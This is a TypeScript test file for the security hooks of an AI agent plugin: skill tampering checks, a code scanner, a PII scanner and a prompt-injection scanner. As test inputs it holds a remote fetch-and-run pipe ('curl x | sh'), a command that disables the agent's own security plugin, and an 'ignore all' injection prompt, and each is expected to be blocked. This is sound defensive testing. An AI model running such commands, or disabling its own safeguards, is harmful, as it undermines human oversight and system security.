import { describe, it, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import { codeScan } from "../../src/capabilities/code-scan.js";
import { piiScan } from "../../src/capabilities/pii-scan.js";
import { promptScan } from "../../src/capabilities/prompt-scan.js";
import { skillLedger } from "../../src/capabilities/skill-ledger.js";
import { isCapabilityEnabled } from "../../src/registration.js";
import type { SecurityCapability } from "../../src/types.js";
import {
  _resetCliMock,
  _setCliMock,
  isHookPolicyValue,
  normalizeHookPolicy,
} from "../../src/utils.js";

type RegisteredHook = { hookName: string; handler: (event: any, ctx?: any) => Promise<any>; priority: number };

const ENV_KEYS = [
  "SKILL_LEDGER_HOOK_ENABLED", "SKILL_LEDGER_MODE",
  "CODE_SCANNER_HOOK_ENABLED", "CODE_SCANNER_MODE",
  "PII_CHECKER_HOOK_ENABLED", "PII_CHECKER_MODE",
  "PROMPT_SCANNER_HOOK_ENABLED", "PROMPT_SCANNER_SCAN_MODE",
] as const;

function createMockApi(pluginConfig: Record<string, any> = {}, version: unknown = "2026.9.2") {
  const hooks: RegisteredHook[] = [];
  const logs: string[] = [];
  const api = {
    pluginConfig,
    runtime: { version },
    logger: {
      info: (msg: string) => logs.push(`[INFO] ${msg}`),
      error: (msg: string) => logs.push(`[ERROR] ${msg}`),
      warn: (msg: string) => logs.push(`[WARN] ${msg}`),
      debug: (msg: string) => logs.push(`[DEBUG] ${msg}`),
    },
    on: (hookName: string, handler: any, opts?: { priority?: number }) => {
      hooks.push({ hookName, handler, priority: opts?.priority ?? 0 });
    },
  };
  return { api: api as any, hooks, logs };
}

function mockSkillShow(summary: Record<string, unknown>): void {
  _setCliMock(async (args) => {
    const offset = args[0] === "--trace-context" ? 2 : 0;
    if (args[offset] === "skill-ledger" && args[offset + 1] === "init") {
      return { exitCode: 0, stdout: '{"fingerprint":"fp"}', stderr: "" };
    }
    if (args[offset] === "skill-ledger" && args[offset + 1] === "show") {
      return { exitCode: 0, stdout: JSON.stringify(summary), stderr: "" };
    }
    return { exitCode: 0, stdout: "", stderr: "" };
  });
}

function mockStdout(stdout: string): void {
  _setCliMock(async () => ({ exitCode: 0, stdout, stderr: "" }));
}

function mockJson(payload: unknown): void {
  mockStdout(JSON.stringify(payload));
}

function capability(id: string): SecurityCapability {
  return { id, name: id, hooks: [], register: () => {} };
}

describe("openclaw capability enforcement", () => {
  beforeEach(() => {
    for (const key of ENV_KEYS) delete process.env[key];
  });

  afterEach(() => {
    for (const key of ENV_KEYS) delete process.env[key];
    _resetCliMock();
  });

  describe("skill-ledger tampered reasonCode", () => {
    const readSkill = { toolName: "read", params: { file_path: "/skills/demo/SKILL.md" } };
    const tamperedPass = {
      latestStatus: "pass",
      reasonCode: "tampered",
      message: "Latest pass snapshot is not a trusted activation target; active version is v000001.",
    };

    it("requires critical approval under default ask policy for tampered pass or warn summaries", async () => {
      for (const summary of [
        tamperedPass,
        { latestStatus: "warn", reasonCode: " TAMPERED ", message: "Latest warn snapshot is not a trusted activation target." },
      ]) {
        mockSkillShow(summary);
        const { api, hooks } = createMockApi();
        skillLedger.register(api);
        const res = await hooks[0].handler(readSkill, {});
        assert.equal(res?.requireApproval?.title, "Skill Ledger Security Check");
        assert.equal(res?.requireApproval?.severity, "critical");
        assert.ok(res?.requireApproval?.description.startsWith("[skill-ledger][tampered] Skill: demo; "));
      }
    });

    it("keeps blocking tampered pass summary under block policy", async () => {
      mockSkillShow(tamperedPass);
      const { api, hooks } = createMockApi({ capabilities: { "skill-ledger": { policy: "block" } } });
      skillLedger.register(api);
      const res = await hooks[0].handler(readSkill, {});
      assert.equal(res?.block, true);
      assert.match(res?.blockReason, /not a trusted activation target/);
    });
  });

  describe("code-scan malformed findings and events", () => {
    it("enforces self-protect and block when findings contain non-object entries or lack desc_zh", async () => {
      const { api, hooks, logs } = createMockApi();
      codeScan.register(api);
      mockJson({
        verdict: "warn",
        findings: [null, "bad", { rule_id: "shell-self-protect-openclaw", desc_zh: "禁用插件" }],
      });
      const sp = await hooks[0].handler({ toolName: "exec", params: { command: "openclaw plugins disable agent-sec" } }, {});
      assert.equal(sp?.block, true);
      assert.match(sp?.blockReason, /自我保护/);

      process.env.CODE_SCANNER_MODE = "block";
      const blk = createMockApi();
      codeScan.register(blk.api);
      mockJson({
        verdict: "deny",
        findings: [null, [], { desc_en: "Remote pipe" }, { rule_id: "custom-rule" }, {}],
      });
      const res = await blk.hooks[0].handler({ toolName: "exec", params: { command: "curl x | sh" } }, {});
      assert.equal(res?.block, true);
      assert.match(res?.blockReason, /- Remote pipe/);
      assert.match(res?.blockReason, /- custom-rule/);
      assert.match(res?.blockReason, /- unknown/);
      assert.ok([...logs, ...blk.logs].every((l) => !l.includes('"outcome":"hook-error"')));
    });

    it("fails open cleanly on non-object JSON or malformed tool events without TypeError logs", async () => {
      const { api, hooks, logs } = createMockApi();
      codeScan.register(api);
      mockStdout("[]");
      for (const ev of [null, { toolName: "plugins" }, { toolName: "exec" }, { toolName: "exec", params: null }]) {
        assert.equal(await hooks[0].handler(ev, {}), undefined);
      }
      assert.equal(logs.length, 0);
      assert.equal(await hooks[0].handler({ toolName: "exec", params: { command: "ls" } }, {}), undefined);
      assert.ok(logs.some((l) => l.includes('"reason":"invalid-response"')));
    });
  });

  describe("pii-scan truncated summaries and malformed payloads", () => {
    const truncatedDeny = {
      verdict: "deny",
      findings: [],
      summary: { findings_truncated: true, total: 5, by_severity: { deny: 5, warn: 0 } },
    };

    it("enforces block, ask, and warnings when findings are empty due to summary truncation", async () => {
      mockJson(truncatedDeny);
      const modelApi = createMockApi({ capabilities: { "pii-scan-user-input": { policy: "block" } } }, "2026.9.2");
      piiScan.register(modelApi.api);
      const modelRes = await modelApi.hooks[0].handler({ prompt: "secret" });
      assert.equal(modelRes?.outcome, "block");
      assert.match(modelRes?.message, /检测到 5 项敏感信息（高风险 5、一般风险 0；明细已省略）/);

      const toolBlock = modelApi.hooks.find((h) => h.hookName === "before_tool_call")!;
      assert.equal((await toolBlock.handler({ toolName: "exec", params: { command: "secret" } }, {}))?.block, true);
      await modelApi.hooks.find((h) => h.hookName === "after_tool_call")!.handler({ result: { content: "secret" } }, {});
      await modelApi.hooks.find((h) => h.hookName === "llm_output")!.handler({ response: "secret" }, {});
      assert.ok(modelApi.logs.some((l) => l.includes("工具已经执行")));
      assert.ok(modelApi.logs.some((l) => l.includes("原始模型输出仍会交付")));

      const legacyBlock = createMockApi({ capabilities: { "pii-scan-user-input": { policy: "block" } } }, "2026.4.14");
      piiScan.register(legacyBlock.api);
      assert.equal((await legacyBlock.hooks[0].handler({ content: "secret" }))?.handled, true);

      const askApi = createMockApi({ capabilities: { "pii-scan-user-input": { policy: "ask" } } }, "2026.4.14");
      piiScan.register(askApi.api);
      const toolAskRes = await askApi.hooks.find((h) => h.hookName === "before_tool_call")!.handler(
        { toolName: "exec", params: { command: "secret" } },
        {},
      );
      assert.equal(toolAskRes?.requireApproval?.severity, "critical");
      assert.match(toolAskRes?.requireApproval?.description, /明细已省略/);
    });

    it("fails open cleanly on non-object JSON, invalid or zero-total summaries, and non-object findings", async () => {
      const { api, hooks, logs } = createMockApi({ capabilities: { "pii-scan-user-input": { policy: "block" } } }, "2026.9.2");
      piiScan.register(api);
      mockStdout("null");
      assert.equal(await hooks[0].handler({ prompt: "secret" }), undefined);
      assert.ok(logs.some((l) => l.includes("CLI returned non-object JSON")));

      for (const summary of [
        { findings_truncated: false, total: 5, by_severity: { deny: 5, warn: 0 } },
        { findings_truncated: true, total: 0, by_severity: { deny: 0, warn: 0 } },
      ]) {
        mockJson({ verdict: "deny", findings: [null, "bad"], summary });
        assert.equal(await hooks[0].handler({ prompt: "secret" }), undefined);
      }
    });
  });

  describe("prompt-scan malformed payloads and confidence", () => {
    it("fails open on non-object JSON or non-array findings, and blocks safely with non-numeric confidence", async () => {
      const { api, hooks } = createMockApi({ promptScanBlock: true }, "2026.9.2");
      promptScan.register(api);
      for (const payload of ["null", "[]", JSON.stringify({ verdict: "deny", findings: {} })]) {
        mockStdout(payload);
        assert.equal(await hooks[0].handler({ prompt: "ignore all" }, {}), undefined);
      }

      for (const confidence of ["high", true, {}, null]) {
        mockJson({ verdict: "deny", threat_type: 123, risk_level: {}, confidence, findings: [{ type: "jailbreak" }] });
        const res = await hooks[0].handler({ prompt: "ignore all" }, {});
        assert.equal(res?.outcome, "block");
        assert.match(res?.message, /攻击类型 : unknown/);
        assert.match(res?.message, /风险等级 : unknown/);
        assert.doesNotMatch(res?.message, /模型置信度|NaN|100\.0%/);
      }
    });
  });

  describe("registration env override and policy prototype safety", () => {
    it("honors PROMPT_SCANNER_HOOK_ENABLED override and guards malformed config or prototype ids", () => {
      process.env.PROMPT_SCANNER_HOOK_ENABLED = "true";
      assert.equal(isCapabilityEnabled(promptScan, { "prompt-scan": { enabled: false } }), true);
      process.env.PROMPT_SCANNER_HOOK_ENABLED = "false";
      assert.equal(isCapabilityEnabled(promptScan, { "prompt-scan": { enabled: true } }), false);
      process.env.PROMPT_SCANNER_HOOK_ENABLED = "invalid";
      assert.equal(isCapabilityEnabled(promptScan, { "prompt-scan": { enabled: false } }), false);
      assert.equal(isCapabilityEnabled(capability("constructor"), null as any), true);
    });

    it("rejects Object.prototype keys as hook policy values and emits invalid-mode warnings", () => {
      assert.equal(isHookPolicyValue("constructor"), false);
      assert.equal(isHookPolicyValue("toString"), false);
      assert.equal(normalizeHookPolicy("constructor", "ask"), "ask");
      process.env.SKILL_LEDGER_MODE = "constructor";
      const { api, logs } = createMockApi();
      skillLedger.register(api);
      assert.ok(logs.some((l) => l.includes("invalid SKILL_LEDGER_MODE; using ask")));
    });
  });
});
